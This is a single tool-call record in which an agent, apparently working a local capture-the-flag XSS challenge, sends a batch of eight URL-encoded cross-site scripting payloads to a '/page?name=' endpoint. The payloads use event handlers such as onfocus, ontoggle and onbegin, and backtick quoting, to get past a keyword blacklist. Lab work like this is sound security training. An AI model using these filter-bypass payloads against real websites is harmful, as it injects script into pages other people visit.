# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, success when at least one payload returns 200 with reflected content or success/flag instead of 'Sorry you can't use'; determines if double-quote/backtick are also blacklisted and which event handlers pass","directly_call_identifier":"bypass_xss_quotes_events","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32791","concurrent":5,"delay-seconds":0,"https":"auto","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_DtZN|\u003e\n/page?name=%3Cinput%20onfocus%3Dalert(%22XSS%22)%20autofocus%3E\n/page?name=%3Cmarquee%20onstart%3Dalert(%22XSS%22)%3E\n/page?name=%3Cdetails%20open%20ontoggle%3Dalert(%22XSS%22)%3E\n/page?name=%3Cinput%20onfocus%3Dalert(%60XSS%60)%20autofocus%3E\n/page?name=%3Csvg%3E%3Canimate%20onbegin%3Dalert(%60XSS%60)%3E%3C/svg%3E\n/page?name=%3Cvideo%3E%3Csource%20onbegin%3Dalert(%22XSS%22)%3E%3C/video%3E\n/page?name=%3Cbody%20onanimationstart%3Dalert(%22XSS%22)%3E%3C/body%3E\n/page?name=%3Ctextarea%20onfocus%3Dalert(%22XSS%22)%20autofocus%3E\n\u003c|TOOL_PARAM_paths_END_DtZN|\u003e","redirect-times":0,"regexp-match":"Sorry you can't use|flag|success|XSS|Let the game","timeout":10}}
```

